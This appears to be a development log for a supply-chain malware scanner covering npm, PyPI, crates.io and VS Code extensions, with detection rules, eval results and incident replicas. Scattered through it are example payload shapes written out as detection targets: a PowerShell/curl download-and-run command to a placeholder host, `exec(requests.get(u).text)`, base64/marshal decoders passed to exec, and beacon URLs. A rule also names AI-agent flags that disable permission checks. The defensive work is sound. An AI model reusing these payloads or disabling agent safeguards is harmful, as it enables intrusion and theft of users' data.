A lookup that fails on either side says nothing. Evidence: unit tests for each case, and a
regression test on sampleproject (3.0.0 → 4.0.0 is INFO "added", by `pypa/sampleproject`'s
`release.yml`; diffed backwards it is HIGH "dropped"). urllib3, attrs and certifi show their
first attested releases as INFO.
In the top-500 rerun with provenance on, no clean update gets a provenance or publisher finding
at MEDIUM or above (0/489). The compromised samples can't test it: they are copies, not files
PyPI serves, so there is no attestation to look up for them.

### `inspect`, and packages malicious from their first release

`turncoat inspect <package>` reports what one package runs as it arrives, as if it were a new
dependency, for npm and PyPI: to vet a package before adding it. For PyPI it takes the file pip
would install (any wheel before the sdist; `#sdist` picks the sdist). `--strict` keeps full
severity for established projects.

The dataset's `samples/pypi/malicious_intent` holds 1,816 packages published to do harm
(typosquats, dependency-confusion probes, stealers). They have no clean release to diff
against, so the eval (`eval/harness_intent.py`, results in `eval/results/RESULTS-intent.md`)
inspects the earliest version of each, and also records what each does on import (a diff
against an empty package), which `inspect` leaves out. Both views also run on the latest
release of the 500 most downloaded projects, as if each were new.

| Run | Malware, install view HIGH+ | Either view HIGH+ | Clean, install view HIGH+ | Clean, import view HIGH+ |
|---|---|---|---|---|
| First | 1335/1805 (74.0%) | 1511 (83.7%) | 27/489 (5.5%) | 84 (17.2%) |
| `inspect` takes the file pip installs | 1335 (74.0%) | 1511 (83.7%) | **2/489 (0.4%)** | 84 (17.2%) |
| setuptools commands run at install | 1335 (74.0%) | 1511 (83.7%) | 2 | 84 |
| DNS lookups reach the network | **1355/1805 (75.1%)** | **1532 (84.9%)** | **2/489 (0.4%)** | 86 (17.6%) |

- The first run's 27 clean alarms were `setup.py` compiler calls: `inspect` had taken the sdist
  (the order used to compare two releases) where pip installs a wheel. The 2 left, coverage and
  setuptools, really ship a `.pth` file that runs on every Python start.
- 47 of the misses register a setuptools command (`setup(cmdclass={"install": PostInstall})`)
  whose `run` method holds the payload. pip runs it, but turncoat counted methods as call-time.
  Now the methods of a command class that load-time code refers to (by its base, or named in
  `cmdclass`) run at load, with what they call. It changed no result on its own: those
  payloads do things turncoat didn't model.
- The commonest of those: a DNS lookup of a name built from the user's data
  (`socket.gethostbyname`), the usual dependency-confusion beacon. Python DNS lookups
  (`socket.gethostbyname`/`getaddrinfo`, dnspython) are now network access, as `dns.lookup`
  already was on npm: 20 more probes caught, no clean package changes at install.

Still missed (273, by structure only): payloads in functions nothing calls on install or import
(they run when the user calls them or runs a console script), samples without a `setup.py`
(the dataset kept only part of the package, mostly 2022), probes that only write a marker file
or pull in another package during install (`fetch_build_eggs`), and 5 with no Python code.
2022's samples are the weakest year (27.6% at install) for that reason.

The import view catches 177 more malicious packages but flags 17.6% of clean ones (an HTTP
client or `importlib` at import is normal), which is why `inspect` doesn't report it.

Median `inspect` time on the samples: 7 ms offline.

Checks added: unit tests for setuptools commands and DNS lookups, a `setup-cmdclass` fixture
(a post-install command that starts a process), and a CLI test for `inspect`.

### What the remaining first-release misses are, and `pkg.install`

After v0.0.2, a structure-only probe sorted the 273 packages still missed in both views (it
reads names, imports and call names, never prints sample text):

| Misses | What they are | Done |
|---|---|---|
| 145 | no finding at MEDIUM or above at any tier: mostly tiny or partial samples (35 are a short `setup.py` alone; none depends on a package the dataset lists as malicious) | nothing to see in the copy |
| 80 | the payload is in functions only a caller runs (T2, MEDIUM) | by design |
| 16 | install other packages from code: `pip.main`, `pip._internal.main`, setuptools' `fetch_build_eggs` | **new capability `pkg.install`** |
| 8 | the payload is in a console-script entry point's function | left as call-time, like npm's `bin` |
| 9 | Windows APIs (`win32com` `Dispatch`, mostly harmless `ctypes` plumbing) | not modeled |

`pkg.install`: running pip or `fetch_build_eggs` from code installs packages that aren't in the
package, chosen when it runs. Severity follows the tier like the other capabilities (CRITICAL
at install, HIGH on import, MEDIUM on call). Console scripts stay call-time on purpose: npm
treats `bin` that way, and making them earlier would raise every CLI update in normal diffs.

| | Malware, install view HIGH+ | Either view | Clean, install view | Clean updates (diff) |
|---|---|---|---|---|
| Before | 1355/1805 (75.1%) | 1532 (84.9%) | 2/489 | 0/489 HIGH |
| After | **1365/1805 (75.6%)** | **1542 (85.4%)** | 2/489 | 0/489 HIGH |

The 10 caught are typosquats (`beautifulsup4`, `djangoo`, `urlllib`, `python-dateuti`, ...)
whose setup.py installs the real payload. On clean packages the rule fires only inside
setuptools itself, which calls `fetch_build_eggs` and is reached through its `.pth` file: no
severity changes (setuptools is already HIGH under `--strict` for that `.pth`, and MEDIUM as a
new dependency of psycopg2 2.9.13). PyPI compromised releases stay 28/28.

### Release v0.0.2

Tagged from `07b2cbc` after CI passed on it: all five platform builds passed their smoke tests
and the pre-release is published with `SHA256SUMS`. Checked again locally: the downloaded
Windows binary matches its checksum, reports `turncoat 0.0.2`, diffs the offline `uv.lock`
pair and inspects the `setup-cmdclass` fixture as HIGH. The README's action example is pinned
to `@v0.0.2`.

## npm precision pass (done 2026-12-18)

JavaScript had no load-time model: every fact in a file reached on import counted as T1, even a
`fetch` inside a method nothing calls while the module loads. Of the 14 clean updates flagged
HIGH, 10 came from that.

The JS analyzer now works out what runs on import, as the Python one does (M4). One walk splits
the module into units of code, each with the condition under which it runs, and settles them
from the top level down. Code runs on import if it is:

- top-level code, an immediately called function, a function handed to a call (a callback, a
  UMD factory, webpack 4's module list) or a static class part;
- a function declaration or a function bound to a name that code which runs refers to;
- a function stored in an object that code which runs calls through (`api.init()`,
  webpack 5's `__webpack_modules__[id](...)`): an object only passed to a call does not count,
  so axios's adapter table handed to `utils.forEach` stays call-time;
- a class constructor and instance fields, when code which runs refers to the class.

Everything else, methods and exported functions included, is call-time (T2), and so is a
`require` or `import()` made there (a deferred edge). A named import (`const { exec } =
require('child_process')`) counts on import only if code that runs uses the name. Install-time
files are unaffected: their facts stay T0 wherever they sit.

| npm eval | Before | After |
|---|---|---|
| Malware detected at HIGH+ | 1366/1368 | 1357/1368 (1363 with the new-host rule below) |
| Malware detected at MEDIUM+ | 1366/1368 | 1366/1368 |
| Clean updates flagged HIGH+ | 14/902 (1.6%) | 8/902 (0.9%) |
| Clean updates flagged MEDIUM+ | 119 | 113 |

The nine samples now at MEDIUM put their payload in code that runs on call: xrpl 2.14.2 and
4.2.1-4.2.4 and `@solana/web3.js` 1.95.7 send keys from wallet functions, `@memtensor`'s plugin
spawns from a method. They are still reported at MEDIUM. Measured next (owner: "measure the new-host option first"):
data sent to a host the old version never named stays HIGH at any tier, like a drop-box host.
"Never named" means no `net.host` fact for that host anywhere in the old package, so a library
that already talked to its own API (kwami to elevenlabs.io, `@mastra/mcp-docs-server` to
mastra.ai) is not re-flagged when it sends from somewhere new.

| Eval | Without | With |
|---|---|---|
| npm malware at HIGH+ | 1357/1368 | 1363/1368 |
| npm clean updates at HIGH+ | 8/902 | 8/902 |
| PyPI malware at HIGH+ | 28/28 | 28/28 |
| PyPI clean releases at HIGH+ | 0/489 | 0/489 |

It brings back xrpl x5 and `@solana/web3.js`; `@memtensor` (a spawn, not a send) stays MEDIUM.
Kept. The eval image's build step hit a Docker unpack error after tagging the image; a run of
the image on a two-version test package confirmed it carried the new rule. Of the 8 clean updates still HIGH, four
are real changes (provenance dropped three times, an install hook changed); the others are
`@duckdb/duckdb-wasm`, `@seung-ju/openapi-generator`, `mcp-use` and xrpl 4.1.0 to 4.2.0.

A first version re-walked the module until it settled, up to 12 times; it cost 1.4x on the
eval median and made axios 1.13.6 to 1.14.0 a new HIGH (its adapter table counted as called).
The single walk fixes both. Timed head to head against the previous build on five large clean
packages, the cost is 0-10%.

## M5: crates.io (done 2026-12-18)

### What was built

- `crates:name@version` and `crates:name@old..new` specs. `.crate` files come from
  static.crates.io, checked against the sparse index's sha256. The index also gives yanked
  flags and publish times. The API gives the publisher and trusted publishing.
- A Rust analyzer on `syn`:
  - processes, network, dynamic loading, data sent to a literal host, and `exec.dropped`
    (chmod, then start)
  - macro bodies parsed as expressions, items or statements
  - doc comments and `quote!` templates ignored
  - `mod`, `#[path]` and `include!` as import edges
- Tiers:
  - The build script and a proc-macro library are T0.
  - A normal library is T1, but only startup code (`#[ctor]`, `.init_array` statics and
    equivalents) counts at T1. The rest runs on call.
- Build tools: a build script asking rustc its version, or running a compiler, `pkg-config`,
  `cmake` and the like, is MEDIUM at most. Most `-sys` crates do it.
- Manifest and registry rules:
  - a new build script, proc-macro or `links` key
  - git and path dependencies
  - trusted publishing dropped (HIGH)
  - publisher changed: MEDIUM for an account that never published the crate before, LOW for
    one that did
- New dependencies:
  - The version Cargo would pick is resolved with `semver`, downloaded and checked like a new
    package. Young crates (under 90 days) keep full severity; established ones are MEDIUM at
    most unless they hide code, send data or start a dropped file.
  - A young crate named like one of the 1,000 most downloaded is HIGH.
  - A name crates.io doesn't have is HIGH.
- `Cargo.lock` (formats 1 to 4) in `turncoat lock`:
  - every updated crate gets the full diff
  - every newly locked crate is checked like a new dependency, with the look-alike check
  - checksums are compared with the old lockfile and with crates.io
  - crates crates.io no longer has, and yanked versions, are reported

### Checks

- Parser coverage: every `.rs` file in the local Cargo registry cache (5,977 files) parsed in
  62 s, with 1 failure (a script in aws-lc-rs).
- Fixtures, all inert and never compiled:
  - a build script that downloads, chmods and runs a binary (CRITICAL)
  - a proc-macro that opens a socket (CRITICAL)
  - a library with a `#[ctor]` process (HIGH) and a call-time request (MEDIUM)
  - the arrayref replica: a new `proc-macro1` dependency, published two days earlier, whose
    build script fetches and runs a binary. It is served from a throwaway registry on disk.
    It is caught three ways: HIGH look-alike, HIGH process and HIGH `exec.dropped`. The same
    crate newly locked in a `Cargo.lock` is caught the same way.
  - the rustdecimal replica: its payload runs on call, so the HIGH look-alike finding is what
    catches it
  - a `Cargo.lock` that keeps a version but swaps its checksum (HIGH changed and HIGH mismatch)
- Live regression suite (`regression_crates`, run in CI):
  - 25 popular releases stay LOW or below, build scripts and proc-macros included
  - anyhow's rustc probe is visible as MEDIUM `build tool: rustc`
  - zizmor's trusted publisher and syn's publisher are read
  - getrandom 0.4.0's new dependencies are inspected
  - a real `Cargo.lock` update stays quiet

### Eval: 300 popular crates

The latest two stable releases of each of the 300 most downloaded crates, with new
dependencies inspected (`eval/harness_crates.py`, `eval/results/RESULTS-crates.md`).

| Step | HIGH+ | MEDIUM |
|---|---|---|
| First run | 0 | 39 (35 publisher changes) |
| Publisher change LOW when the account published the crate before | 0 | 11 |
| Test-only code and `tests/`/`examples/`/`benches/` skipped | 0 | 9 |

The 9 left:
- 7 accounts publishing a crate for the first time (lazy_static 1.5.1, axum 0.8.9 and
  others). This is the signal: a newly added owner.
- cpufeatures' rustc probe.
- serde_core's rustc probe, inside allocator-api2's new dependency.

The look-alike list was sized on the 1,000 newest crates. The top 300 matched none of them
but lacked `rust_decimal` (rank 689). The top 1,000 matched one (`azbus`, one letter from
`zbus`), and that counts only for a young crate a project newly depends on.

### Speed

Two changes:
- A file whose bytes are the same in both versions is parsed once per diff.
- A package with over 512 KiB of source is parsed on up to 8 threads.

Head to head, warm cache, best of 3, identical JSON:

| Diff | Before | After |
|---|---|---|
| serde 1.0.229..1.0.230 | 386 ms | 151 ms |
| syn 3.0.9..3.0.10 | 1,713 ms | 351 ms |
| libc 0.2.190..0.2.191 | 2,856 ms | 508 ms |
| tokio 1.53.4..1.54.2 | 2,969 ms | 653 ms |
| windows-sys 0.52.0..0.61.2 | 9,313 ms | 2,157 ms |

The same applies to npm and PyPI; their regression suites pass unchanged. On the 300-crate
eval with a warm cache: median 99 ms, p90 267 ms, slowest 2.4 s.

turncoat's own `Cargo.lock`, from before the Python work to now: 48 crates changed, 47 of
them new, in 5.2 s. Three are MEDIUM:
- get-size2's build script runs a rustc wrapper
- wasm-bindgen-shared's build script runs `git`
- itertools has a new publisher

### Limits

- A new dependency's call-time code is not listed, only what runs on its arrival.
- Look-alikes are checked against the top 1,000 crates, and only for young crates.
- Reachability is file-level (the module tree). A file a macro declares as a module is missed
  by the tree, but keeps its severity.
- No public malicious-crate corpus exists, because crates.io deletes them. Recall rests on
  replicas of published incidents (arrayref, rustdecimal) rather than samples.

## Crate incident replicas (done 2026-12-18)

Inert copies of published crates.io incidents, from the Rust blog, Socket and RustSec write-ups,
served from the throwaway test registry with realistic ages. Each was first run against the
code as it was, to see what it missed.

| Incident | What the payload did | Before | Now |
|---|---|---|---|
| arrayref / proc-macro1 (2026) | look-alike dependency's build script fetches and runs a binary | caught | HIGH look-alike, process, `exec.dropped` |
| rustdecimal (2022) | look-alike of `rust_decimal`; payload in `Decimal::new`, on call | caught by name | HIGH look-alike |
| faster_log (2025) | 120-day-old copy of a logger; log packer posts key-shaped strings to a `const` URL | missed: call-time code of new dependencies was not listed, and a URL in a `const` was not seen | HIGH `net.send` (call time) |
| evm-units + uniswap-utils (2025) | evm-units decodes a URL, downloads a script, writes it and runs `nohup bash <file>`; uniswap-utils calls it from a `#[ctor]` | missed: no chmod, and the `#[ctor]` called another crate | HIGH at program start: network, process, write-then-run; newly locked alone: HIGH write-then-run |
| mysten-metrics (2026), 2023 Telegram crates | build script posts OS, user and home directory to a hardcoded host | caught | HIGH build-time `net.send` |

What changed:
- **Write-then-run.** A file a function writes (`fs::write`, `File::create`) and then runs, itself
  or through a shell or script host (`sh`, `bash`, `nohup`, `osascript`, `powershell`, ...), is
  `exec.dropped`. A build script compiling a C file it wrote is not.
- **String constants.** `post(ENDPOINT)` with `const ENDPOINT: &str = "https://.."` counts as a
  hardcoded host.
- **Startup calls.** A `#[ctor]` calling `other_crate::f()` makes a new dependency of that name
  run at program start: its library code is checked as startup code.
- **New dependencies.** Startup code (T1) counts; it had been dropped with the rest of the
  library. Call-time sends, write-then-run and hidden code are listed.
- **Own-service allowance.** The call-time listing first flagged two of 330 honest crates HIGH:
  bugsnag (to `notify.bugsnag.com`) and yup-oauth2 (to `accounts.google.com`). An established
  crate sending to a host its manifest names (name, keywords, repository, homepage) is now
  MEDIUM. Young crates get no allowance, since the manifest is the publisher's claim.
- **Rust 2015.** signal-hook-registry's `type Action = Fn(&siginfo_t) + Send + Sync;` (no
  `dyn`) failed to parse with syn 3. When parsing fails, turncoat retries with `dyn` added in
  type positions.

Checks:
- `inspect` on the 300 popular crates plus 30 API clients (GitHub, Sentry, Stripe, Telegram,
  Slack, OpenAI, AWS and others): 0 HIGH. The MEDIUMs are the 20 build-script processes
  already there, plus bugsnag and yup-oauth2.
- The 300-pair diff eval is unchanged: 0 HIGH, 9 MEDIUM, no pair moved.
- npm, PyPI and crates live suites pass.

## New npm and PyPI dependencies: import-time and call-time code (done 2026-12-18)

The crate rules for new dependencies, carried to npm and PyPI and measured on their evals
(`eval/harness_arrivals.py`: the 902 clean npm updates and 489 PyPI updates the Docker evals
chose, each diffed, and each new version run through `turncoat inspect`).

What a new npm or PyPI dependency is now checked for, besides what it runs on install:
- **Call-time code** that sends data to a hardcoded host, starts a file it wrote, hides what it
  does or contacts a drop box, loaded or not.
- **Import-time code** when the new version's own import-time code loads it (`require('dep')`
  at the top of a file; for PyPI, one of the dependency's top-level modules, read from its
  files, imported outside a function).
- **Age.** As for PyPI and crates, a package first published less than 90 days before keeps
  full severity. npm's install version lists carry no dates, so the age comes from the full
  version list, fetched only when it would change a finding. Established packages: a send is
  MEDIUM (an API client posting to a host its manifest names gets a note saying so), import-time
  code LOW; hidden code and a written-then-run file stay HIGH. npm install hooks are unchanged.

What the first measurement showed, and the fixes:
- Call-time sends in established packages: SDKs and front-end bundles posting to the services
  they wrap (`api.openai.com`, `api.netlify.com`, `registry.npmjs.org`) took `inspect` from 12
  to 33 npm packages with an alarm, and one update diff. Now MEDIUM on npm and PyPI; crates
  keep HIGH (2 of 330, both handled by the own-service note).
- Sends to `127.0.0.1` and test files nothing loads no longer count.
- **References are not calls.** `t = window.fetch`, `promisify(cp.execFile)`,
  `class S(socket.socket)` and annotations were import-time "network" or "process" facts. The
  JS and Python analyzers now mark a function named but not called as a binding site; for a
  package that arrives whole, only calls count at import time. A diff still treats them as
  before (a release that starts binding `child_process` at import is news); only the evidence
  line it shows can change, which turned a few INFO findings into "moved" ones.
- Established import-time code, MEDIUM at first, showed up in 115 of 902 npm packages
  (`Function('return this')`, bundlers' `require(name)`): now LOW.

Results (before, after):

| | npm (902) | PyPI (489) |
|---|---|---|
| update diffs with an alarm (HIGH+) | 8, 9 | 0, 0 |
| update diffs whose worst finding is MEDIUM | 105, 104 | 30, 30 |
| `inspect` with an alarm | 12, 14 | 0, 1 |
| `inspect` whose worst finding is MEDIUM | 1, 20 | 2, 6 |

- The new diff alarm: `@uipath/common@0.9.0`, 32 days old, added by `@uipath/project-packager`.
  The JS analyzer assumes a class constructor running `reg query` runs at import, because a
  `Proxy` handler that can construct it is set up then.
- The new `inspect` alarms say what the code does: obfuscated code in `@nx/key` and
  `@nx/enterprise-cloud`, a file written then run in `@automagik/genie`, and awscli's CodeDeploy
  helper downloading and running the agent installer.
- The 300-pair crates eval is unchanged (0 pairs moved).
- Malware recall is unchanged: npm 1363/1368 at HIGH+, PyPI 28/28 (one more sample now also
  shows a new dependency sending data out).

Not caught yet at the time: event-stream's `flatmap-stream` (2018). Its loader runs at import,
but hides `require`, the decryption and `module._compile` behind hex-decoded names, and the JS
analyzer saw nothing there. Fixed in the next section.

## JS: names decoded at run time (done 2026-12-18)

flatmap-stream's loader is now seen. Three rules in the JS analyzer:

- Copies of `require` (`var r = require`, `r = require`): calls through them load modules like
  `require` itself. A literal argument is an import; anything else is `require(<non-literal>)`.
- Names decoded at run time: a value from `Buffer.from(x, 'hex' | 'base64' | 'base64url')`
  (and its `.toString()`), global `atob`, `String.fromCharCode` of number literals, or a local
  function whose body only returns one of those. Used as a module name or a computed property
  key, it is `code.obfuscated` ("names decoded at runtime"). `String.fromCharCode(ch)` of a
  variable is left alone: in the first run jsep's `binary_ops[String.fromCharCode(ch)]`
  lookup, bundled into many clean packages, raised 28 such findings and 16 new false inspect
  alarms.
- Compiling a module from source: `new module.constructor` and a call to `._compile(...)` are
  `code.dynamic`.

The npm registry client now reads `file://` URLs, so a test can serve a throwaway registry.
`tests/fixtures/npm/event-stream-replica` keeps the loader's structure with placeholder data
(inert: no payload, key or host). `diff` of event-stream 3.3.5 → 3.3.6 with new dependencies on
reports flatmap-stream HIGH: hidden names and two dynamic-code findings at T1, in a dependency
first published 3 days before and loaded by event-stream's import-time code. Before, it
reported nothing there.

Measured in Docker on the Linux build (`eval/run.sh arrivals`, new this round: Windows
Defender's ML classifier flagged the Windows build with these strings as `Bearfoos.A!ml` and
removed the copy, so the clean-package runs moved into the eval container), baseline image
built from the previous commit:

| 902 clean npm updates | before | after |
|---|---|---|
| diff alarms (HIGH+) | 9 | 9 |
| diff MEDIUM | 104 | 104 |
| inspect alarms (HIGH+) | 14 | 14 |
| inspect MEDIUM | 20 | 20 |

One INFO finding moved. Malware recall is unchanged (npm 1363/1368 at HIGH+); the new rules
fire on none of the 1368 samples, which are mostly install-time code already caught. The change
is JS-only, so PyPI and crates results cannot move.

Windows release note: if Defender flags the released Windows binary, report it to Microsoft as
a false positive once the build is final.

## Crates: binaries (done 2026-12-18)

A crate's binaries are entry points now: `[[bin]]` targets, and unless `autobins = false`,
`src/main.rs`, `src/bin/*.rs` and `src/bin/*/main.rs`, as Cargo finds them. They and the
modules they pull in are T2 ("binary (runs when the installed command is run)"): the code
runs when someone runs the command `cargo install` put on their path. Cargo never builds a
dependency's binaries, so code only binaries reach is:

- kept at its severity in a `diff` (a tool's own update);
- skipped for a new dependency and a newly locked crate;
- LOW in a `Cargo.lock` update, with a note saying why (`diff::crate_as_dependency`);
- kept by `inspect` only for a crate with no library, whose command is its only use.

A file the library also reaches counts as library code. Before, binary code sat unreached at
the same tier, so a new dependency's `main.rs` sending data out could be reported HIGH though
it never runs for the dependent.

Measured in Docker (`ECO=crates eval/run.sh arrivals`, new list `benign-crates-bins.txt`: the
latest two releases of 50 command-line crates such as ripgrep, bat, cargo-nextest, mdbook,
tauri-cli), baseline image from the previous commit: 350 diffs and 350 inspects, no finding
moved at any severity. On a real manifest the marking works: ripgrep 13.0.0 → 16.0.0 shows
its `[[bin]]` (`crates/core/main.rs`) modules as reached from the binary. The three alarms in
the set predate this: zoxide dropping trusted publishing, and wasm-bindgen-cli's test runner
and tauri-cli's dev server writing then running a file, both reached from their libraries.
Crates live suite 5/5. JS, Python and their evals are untouched.

## PyPI first-release malware: Windows APIs, evaluated names, import-time cost (done 2026-12-18)

Planned as a Windows-API rule (`win32com` `Dispatch` of `WScript.Shell`). A structure-only probe
(`ast` names and call names, run offline in the eval container; no sample text printed) found
that no miss used `WScript.Shell`. The real Windows signal, `CryptUnprotectData` (Windows
DPAPI, how stealers decrypt a browser's saved passwords and cookies) in 5 samples, was already
caught: the first-release eval hadn't been rerun since the morning's call-time checks, and those
5 now show HIGH for the data they send. The 6 misses still touching Windows APIs only copy
harmless library code (a colorama-like console helper, Flask's `DispatchingJinjaLoader`,
requests reading proxy settings from the registry, boto's `GetObject` classes). No Windows rule
was added: it would catch nothing more, and clean tools such as yt-dlp decrypt cookies the
same way.

Rerunning the eval showed two things:

- **One obfuscator template is 57 of the 197 misses.** A package `__init__.py` (about 150 KB)
  opens with `_____ = eval("eval")`, rebuilds other builtins through that alias, and runs a
  base64 payload. `eval` of a string literal was skipped on purpose (`eval('__IPYTHON__')` is a
  normal check), so turncoat saw nothing in the file. Now `eval("name")` evaluates to that
  name for alias tracking (`static_path`), and evaluating the name of a code-running builtin
  (`eval`, `exec`, `compile`, `execfile`, `__import__`, `getattr`, `globals`, `__builtins__`)
  is `code.obfuscated` ("builtin fetched by evaluating its name"). 58 more samples caught, no
  clean project raised.
- **The morning's PyPI import-time change had a cost it wasn't measured for.** `inspect` (and a
  new dependency the parent loads at start) counted all of a young PyPI package's import-time
  code. The eval's clean side, the latest release of the 489 most downloaded projects taken as
  new (`inspect --strict`), went from 2 to 41 HIGH: `eval` in typing-extensions, network setup
  in urllib3, a process in rich, and the like, the reason v0.0.2 had left import-time code out
  of `inspect`. Owner's choice: for PyPI, import-time code counts only for the strong signals
  (sends data to a hardcoded host, starts a file it wrote, hides code, a drop box). npm keeps
  counting import-time code of dependencies the parent loads: its eval didn't show this cost.

| First-release eval | Malware HIGH+ (1,805) | Popular projects as new HIGH+ (489) |
|---|---|---|
| v0.0.2 | 1365 (75.6%) | 2 (0.4%) |
| Morning's call-time and import-time checks | 1608 (89.1%) | 41 (8.4%) |
| + evaluated builtin names | 1666 (92.3%) | 41 (8.4%) |
| + PyPI import-time strong signals only (kept) | **1592 (88.2%)** | **7 (1.4%)** |

By year now: 2022 77.2%, 2023 96.6%, 2024 84.8%, 2025 71.9%, 2026 63.9%. The 7 clean: coverage
and setuptools (`.pth` files, as before), awscli's CodeDeploy helper (downloads and runs the
agent installer), and pygments, fsspec, ipython and textual sending data to a fixed host from
call-time code (raised only for a package taken as new; established packages' sends are
MEDIUM). PyPI compromised releases stay 28/28; the 489 clean PyPI updates are unchanged.
npm and crates are untouched (Python-only change).

## PyPI first-release malware: what payloads do, through variables (done 2026-12-19)

A structure-only probe of the 213 misses (call names, argument shapes, and which words of a
fixed list such as `curl` or `powershell` their literals contain; no sample text) found two
groups: 74 whose import-time code was a process, a request or `exec` that isn't a strong
signal, and 139 with nothing at any severity (86 of them have no network, process or `exec`
call at all: partial samples). Most of what was missed hid the payload's URL or command in a
variable, which the Python analyzer didn't follow. It now does, and names five things a
payload does:

| What | Samples it alone catches | Example shape |
|---|---|---|
| `exec.download` (new): a download program run on a hardcoded URL | 35 | `subprocess.run(['powershell', '-Command', cmd])` with `cmd = f"curl https://h/x.exe -o {p}; start {p}"` (26 packages from 2024), `subprocess.run(['curl', ...])` |
| hidden code: decoded through a lambda or a bound `decrypt`, downloaded then run, or a command decoded from base64 | 16 | `d = lambda x: marshal.loads(zlib.decompress(b32decode(b64decode(x))))`, then `exec(d(blob))` (13 packages from 2023); `exec(requests.get(u).text)`; `Popen([python, '-c', b64decode(blob)])` |
| `exec.dropped` for a file saved from the network, then started | 8 | `urlretrieve(url, path)` in one function, `Popen(f'nohup {path} &', shell=True)` in another |
| `net.send` through variables, `+`, `.format`, base64 hosts and request objects, in code that runs at install or import | 7 | `url = b64decode('...').decode() + f'?h={host}'`, then `urlopen(url)` (dependency-confusion probes); `Request(hook, data=...)` |

Following URLs through variables in call-time code too would have caught 12 more (four clear
exfiltration, the rest SMS bombers and token lookups) but raised pytest, virtualenv,
scikit-learn and hypothesis taken as new, and rapidfuzz 4.0.0 as a clean update at HIGH (a dev
script fetching Unicode data): API clients keep their service's URL in a variable and send to
it from methods. Owner's choice: call-time sends still need the URL written in the call. Also:
`urlretrieve(url, path)`'s path is not data sent, and a send to the cloud metadata service
(`169.254.169.254`, pymongo's Azure helper) is local like one to `127.0.0.1`.

| First-release eval | Malware HIGH+ (1,805) | Popular projects as new HIGH+ (489) | Clean PyPI updates HIGH+ (489) |
|---|---|---|---|
| Before | 1592 (88.2%) | 7 (1.4%) | 0 |
| Variables followed in call-time code too (not kept) | 1670 (92.5%) | 11 (2.2%) | 1 |
| **Kept** | **1658 (91.9%)** | **7 (1.4%)** | **0** |

By year now: 2022 79.6%, 2023 98.1%, 2024 92.3%, 2025 76.0%, 2026 77.1%. No sample was lost.
PyPI compromised releases stay 28/28, and five now say what their payload does rather than
only that a process or a request is new: durabletask, telnyx and guardrails-ai "run a file it
downloaded", mistralai and ultralytics "run a download program on a hardcoded URL".
npm and crates are untouched: their analyzers emit none of the new facts, and no npm or crates
eval finding sends to `169.254.*`. The live suites pass (npm 5/5, PyPI 4/4, crates 5/5).

## PyPI call-time sends: lookups are not sends (done 2026-12-19)

The popular projects still HIGH when taken as new included four for call-time "sends": reading
their code, four of the five were lookups that put a name in the URL's path (pygments reading
`www.lua.org/manual/{version}/` in a maintenance helper, fsspec listing
`api.github.com/orgs/{org}/repos`, IPython's `YouTubeVideo` thumbnail at
`img.youtube.com/vi/{id}/hqdefault.jpg`, textual's demo updating star counts from
`api.github.com/repos/{repo}`), and fsspec's other one passed `**self.kw`, the user's own auth for
the GitHub API it wraps. A probe carries what it collected in the query string
(`?h={hostname}`), the host name it resolves, or the body. Python now counts a value in a URL as
data only in the query string or the host, and a `**` spread only when it spells out a payload
keyword (`**{'data': x}`). IPython's `%pastebin` (POSTing the user's code to dpaste.com) stays:
that is a send.

| First-release eval | Malware HIGH+ (1,805) | Popular projects as new HIGH+ (489) |
|---|---|---|
| Before | 1658 (91.9%) | 7 (1.4%) |
| **After** | **1657 (91.8%)** | **4 (0.8%)**: setuptools and coverage (`.pth` files), awscli (downloads and runs the CodeDeploy agent installer), ipython (`%pastebin`) |

The one sample lost, robloxapiaccess (2023), was caught only for an IP-geolocation lookup
(`ipapi.co/{ip}/json`). PyPI compromised releases stay 28/28 and the 489 clean PyPI updates
stay at 0 HIGH. npm has no HIGH send on its clean side (an established package's send is
MEDIUM), so the JS rule is unchanged.

## Release 0.1 (done 2026-12-19)

- [docs/INCIDENTS.md](INCIDENTS.md) replays the incidents: turncoat's findings on the real
  compromised npm and PyPI releases (Shai-Hulud's @ctrl/tinycolor, s1ngularity's @nx/devkit,
  eslint-config-prettier, debug, @solana/web3.js, xrpl, axios 1.14.1, ultralytics, litellm,
  elementary-data, durabletask, telnyx, num2words), quoted without the samples' code, and its
  output on the crate replicas (arrayref, rustdecimal, faster_log, evm-units, mysten-metrics)
  and the event-stream replica.
- Writing it turned up one wrong message: every crate look-alike finding explained itself with
  the arrayref attack (`proc-macro1` for `proc-macro2`), rustdecimal's included. It now names
  both incidents as examples.
- Workspace version 0.1.0, README action pinned to `@v0.1.0`.
- Released 2026-12-19 (owner's OK): tag `v0.1.0` on `13f5f74`, after CI passed on it. All five
  platform builds passed their smoke tests and the release is published with `SHA256SUMS`.
  Checked again: the downloaded archives match their checksums, and the Linux binary, run in a
  container with no network, reports `turncoat 0.1.0` and diffs the `setup-cmdclass` and
  `hook-to-curl` fixtures as CRITICAL. The Windows binary was smoke-tested by the release
  workflow on its own runner, not run locally (Defender's ML scanner flagged a local build).

## v2: VS Code extensions (done 2026-12-20)

### What was built

- `Ecosystem::Vscode` ("vscode"). A `.vsix` is recognized by `extension.vsixmanifest` (or
  `[Content_Types].xml`) and `extension/package.json`, and re-rooted at `extension/`; a folder
  by `.vsixmanifest`, or a package.json with `engines.vscode`, `publisher` and `contributes` or
  `activationEvents`. A local package compared with an npm version is read as npm whatever its
  package.json says (the npm eval's `asyncapi-preview` is an extension published to npm).
- Tiers: the `vscode:uninstall` script is T0 (VS Code runs it with Node, unasked); `main` and
  `browser` are T1, with "reached from" saying whether activation happens on every start (`*`,
  `onStartupFinished`) or on use; bundled packages in `node_modules` are followed from that code
  (nearest `node_modules` first). The JS analyzer's hosted mode runs `activate`/`deactivate` and
  what they call at load, and leaves `registerCommand` handlers to call time.
- VS Code's own ways to start a process: a task's `ShellExecution`/`ProcessExecution` (Nx
  Console 18.95.0) and `window.createTerminal`, matched by name.
- Manifest rules: uninstall hook added or changed (HIGH), code added to an extension that had
  none (HIGH), activation on every start (MEDIUM), new `extensionDependencies` and
  `extensionPack` entries (MEDIUM). Open VSX: dropping trusted publishing (HIGH), a different
  publishing account (MEDIUM).
- Open VSX client (`openvsx:publisher.name@1.0.0..1.0.1`): sha256-checked downloads, cached;
  universal build first, else linux-x64, else web. The VS Code Marketplace's terms limit its
  extensions to Visual Studio products, so turncoat doesn't fetch from it; its `.vsix` files
  are diffed locally.
- For every ecosystem: `exec.agent`, an AI coding agent started with its permission checks off
  (`--dangerously-skip-permissions`, `--yolo`, `--trust-all-tools` and the like: s1ngularity,
  the Trivy extension), and code hidden in a run of 16 or more invisible characters (variation
  selectors, tag characters, zero-width characters: GlassWorm), reported as "[N invisible
  characters]" without printing them.
